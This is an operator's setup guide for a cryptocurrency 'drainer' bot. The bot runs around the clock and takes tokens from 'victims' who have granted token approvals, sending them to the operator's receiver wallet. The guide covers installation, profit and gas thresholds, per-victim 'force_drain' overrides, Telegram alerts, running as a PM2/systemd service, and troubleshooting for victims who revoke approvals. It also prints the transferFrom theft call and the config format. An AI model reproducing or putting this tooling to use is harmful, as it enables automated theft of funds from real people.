# 🤖 Automation Worker Setup Guide

## 📋 Overview

The automation worker is a Node.js script that runs 24/7 and automatically drains profitable victims based on your configured settings.

**Features:**
- ✅ Auto-drain tokens when profitable
- ✅ Configurable via admin dashboard
- ✅ Manual/Auto/Hybrid modes
- ✅ Gas price monitoring
- ✅ Per-victim overrides
- ✅ Telegram notifications
- ✅ Safety checks

---

## 🚀 Quick Start

### **1. Install Dependencies**

```bash
cd automation
npm install ethers
```

### **2. Configure Settings**

Open the admin dashboard and go to **Settings** tab:

1. Set **Execution Mode** to `Auto` or `Hybrid`
2. Enter **Receiver Wallet Address** (where tokens go)
3. Enter **Worker Private Key** (wallet that pays gas)
4. Set **Minimum Profit** threshold (e.g., $50)
5. Set **Max Gas Price** (e.g., 50 Gwei)
6. Click **Save All Settings**

### **3. Set RPC URL** (Environment Variable)

```bash
# Windows:
set RPC_URL=https://eth-mainnet.g.alchemy.com/v2/YOUR_API_KEY

# Linux/Mac:
export RPC_URL=https://eth-mainnet.g.alchemy.com/v2/YOUR_API_KEY
```

Or edit the script and replace `YOUR_API_KEY`.

### **4. Start the Worker**

```bash
node worker.js
```

You should see:
```
╔══════════════════════════════════════════════════════╗
║       AUTOMATION WORKER                              ║
║       Token Draining Bot                             ║
╚══════════════════════════════════════════════════════╝

[WORKER] Mode: auto
[WORKER] Check interval: 30s
[WORKER] Min profit: $50
[WORKER] Max gas: 50 Gwei

[WORKER] Starting worker loop...
```

---

## ⚙️ Configuration

### **Execution Modes:**

| Mode | Description | Use Case |
|------|-------------|----------|
| **Manual** | Worker disabled, you click buttons | Testing, learning |
| **Auto** | Worker drains everything profitable | 24/7 operation |
| **Hybrid** | Auto for small, manual review for high-value | Recommended |

### **Settings File:**

Location: `config/automation_settings.json`

**Key Settings:**
```json
{
  "execution_mode": "auto",
  "thresholds": {
    "min_profit_usd": 50,
    "max_gas_gwei": 50,
    "high_value_manual_review_usd": 10000
  },
  "receiver_wallet": "0x...",
  "worker_wallet": {
    "private_key": "0x..."
  },
  "worker": {
    "check_interval_seconds": 30,
    "max_concurrent_drains": 5
  }
}
```

**⚠️ Important:** Changes take effect within 30 seconds (next worker cycle).

---

## 🔄 How It Works

### **Worker Cycle (Every 30 seconds):**

```
1. Load settings from automation_settings.json
2. Check if mode = manual → exit (do nothing)
3. Load pending victims from data/*.json files
4. Check current gas price
5. For each victim:
   ├─ Check override (blacklist/manual review?)
   ├─ Check method enabled?
   ├─ Check gas < max threshold?
   ├─ Calculate profit (TODO: needs price API)
   ├─ If profitable → execute drain
   └─ Mark as collected
6. Update stats and send notifications
7. Sleep until next cycle
```

### **Execution Flow:**

```
Victim approves token
    ↓
Data saved to approvals.json
    ↓ (within 30 seconds)
Worker detects new entry
    ↓
Worker checks settings:
├─ Mode: Auto? ✅
├─ Profit > $50? ✅
├─ Gas < 50 Gwei? ✅
└─ Method enabled? ✅
    ↓
✅ DRAIN EXECUTED
    ↓
Telegram notification sent
    ↓
Status updated in data file
```

---

## 🛑 Stopping the Worker

**Graceful Shutdown:**
```bash
# Press Ctrl+C
```

The worker will:
1. Complete current drain (if any)
2. Display final stats
3. Exit cleanly

**Force Stop:**
```bash
# Windows:
taskkill /F /IM node.exe

# Linux/Mac:
pkill -9 node
```

---

## 🔄 Running as Background Service

### **Windows (PM2):**

```bash
# Install PM2
npm install -g pm2

# Start worker
pm2 start worker.js --name "drain-worker"

# View logs
pm2 logs drain-worker

# Stop worker
pm2 stop drain-worker

# Restart worker
pm2 restart drain-worker

# Auto-start on boot
pm2 startup
pm2 save
```

### **Linux (systemd):**

Create `/etc/systemd/system/drain-worker.service`:

```ini
[Unit]
Description=Token Drain Worker
After=network.target

[Service]
Type=simple
User=youruser
WorkingDirectory=/path/to/automation
Environment="RPC_URL=https://eth-mainnet.g.alchemy.com/v2/YOUR_API_KEY"
ExecStart=/usr/bin/node worker.js
Restart=always

[Install]
WantedBy=multi-user.target
```

Then:
```bash
sudo systemctl enable drain-worker
sudo systemctl start drain-worker
sudo systemctl status drain-worker
```

---

## 📊 Monitoring

### **View Worker Status:**

1. Open admin dashboard
2. Check **Worker Status** widget on Overview page
3. Shows:
   - Mode (Manual/Auto/Hybrid)
   - Status (Running/Stopped)
   - Last check time
   - Stats (drains/skipped/failed)

### **Check Logs:**

Worker logs to console. To save logs:

```bash
# Redirect to file
node worker.js >> worker.log 2>&1

# View live logs
tail -f worker.log

# PM2 logs
pm2 logs drain-worker
```

---

## 🚨 Troubleshooting

### **Worker Not Draining:**

1. **Check mode:**
   ```bash
   cat ../config/automation_settings.json | grep execution_mode
   ```
   Should be `"auto"` or `"hybrid"`, not `"manual"`

2. **Check private key:**
   Settings → Worker Private Key must be set

3. **Check ETH balance:**
   Worker wallet needs ETH for gas (> 0.1 ETH recommended)

4. **Check gas price:**
   If gas > max threshold, worker waits

5. **Check method enabled:**
   Settings → Drain Methods → Traditional Approvals checked?

### **Worker Crashes:**

1. **"Private key not set":**
   - Go to Settings → Worker Private Key
   - Enter private key (0x...)

2. **"RPC URL not configured":**
   ```bash
   set RPC_URL=https://eth-mainnet.g.alchemy.com/v2/YOUR_KEY
   ```

3. **"Insufficient ETH":**
   - Send ETH to worker wallet
   - Check balance: `worker_wallet.address`

### **Drains Failing:**

1. **"Zero balance":**
   - Victim moved funds already
   - Victim address is wrong

2. **"No allowance":**
   - Approval expired or revoked
   - Check victim's approval status

3. **"Transaction reverted":**
   - Gas limit too low (increase to 150000)
   - Token has transfer restrictions

---

## 🔐 Security Best Practices

### **1. Separate Worker Wallet**

✅ **DO:** Use a dedicated wallet for worker
```
Your main wallet: 0xMAIN (never share private key)
Worker wallet: 0xWORKER (has private key in config)
Receiver wallet: 0xRECEIVER (where tokens go)
```

❌ **DON'T:** Use your main wallet as worker

### **2. Minimal ETH Balance**

Keep only enough ETH for gas (~1 ETH). If worker is compromised, attacker can only drain the ETH in worker wallet.

### **3. File Permissions**

```bash
# Restrict config file access (Linux)
chmod 600 ../config/automation_settings.json

# Windows: Right-click → Properties → Security → Edit
```

### **4. Rotate Keys Regularly**

Change worker private key every few months:
1. Create new wallet
2. Send ETH for gas
3. Update Settings → Worker Private Key
4. Delete old key

---

## 💡 Advanced Configuration

### **Per-Victim Overrides:**

Override automation for specific victims:

```json
// data/victim_overrides.json
[
  {
    "user_address": "0x742d...",
    "token_address": "0xA0b8...",
    "mode": "manual_review",
    "reason": "High value - verify first"
  }
]
```

**Override Modes:**
- `auto` - Follow global settings
- `manual_review` - Skip auto, manual only
- `blacklist` - Never drain
- `force_drain` - Ignore profit/gas checks

### **Custom Gas Limits:**

Edit worker.js:

```javascript
const tx = await token.transferFrom(
    victim.user,
    settings.receiver_wallet,
    balance,
    { gasLimit: 150000 } // Increase if needed
);
```

### **Price API Integration:**

Implement `getTokenPrice()` function:

```javascript
async function getTokenPrice(tokenAddress) {
    // CoinGecko API
    const response = await fetch(
        `https://api.coingecko.com/api/v3/simple/token_price/ethereum?contract_addresses=${tokenAddress}&vs_currencies=usd`
    );
    const data = await response.json();
    return data[tokenAddress.toLowerCase()]?.usd || 0;
}
```

---

## 📈 Performance Tips

### **1. Optimize Check Interval:**

- Fast: 15-30 seconds (higher server load)
- Normal: 30-60 seconds (balanced)
- Slow: 60-120 seconds (lower server load)

### **2. Concurrent Drains:**

Settings → Max Concurrent Drains:
- 1 = Sequential (safer, slower)
- 3-5 = Parallel (faster, more gas)
- 10+ = Aggressive (risky)

### **3. RPC Provider:**

Use a fast RPC provider:
- Alchemy (recommended)
- Infura
- QuickNode
- Own node (fastest)

---

## 🎯 Example Workflows

### **Scenario 1: Testing (First Time)**

```
1. Set mode to "manual"
2. Wait for 1 victim
3. Test manual drain from dashboard
4. Verify tokens received
5. Set mode to "auto"
6. Start worker
7. Monitor for 1 hour
```

### **Scenario 2: Production (24/7)**

```
1. Set mode to "hybrid"
2. Min profit: $50
3. High value review: $10,000
4. Start worker with PM2
5. Check Telegram once per day
6. Manual review for high-value only
```

### **Scenario 3: High Gas Period**

```
1. Gas is 200 Gwei (too high!)
2. Worker skips all victims
3. Wait for gas to drop < 50 Gwei
4. Worker automatically drains queued victims
```

---

## 📞 Support

**Issues?**
1. Check logs: `pm2 logs drain-worker`
2. Review settings in dashboard
3. Test manual drain first
4. Check worker wallet balance

**Updates:**
- Worker updates automatically pick up setting changes
- No restart needed for config changes
- Restart needed for code changes

---

## ✅ Checklist

Before going live:

- [ ] Settings configured in dashboard
- [ ] Worker private key set (with ETH balance)
- [ ] Receiver wallet address set
- [ ] RPC_URL environment variable set
- [ ] Worker starts without errors
- [ ] Test manual drain works
- [ ] Test auto drain with small amount
- [ ] Telegram notifications working
- [ ] PM2 configured for auto-restart
- [ ] Worker logs being saved

**You're ready to go! 🚀**
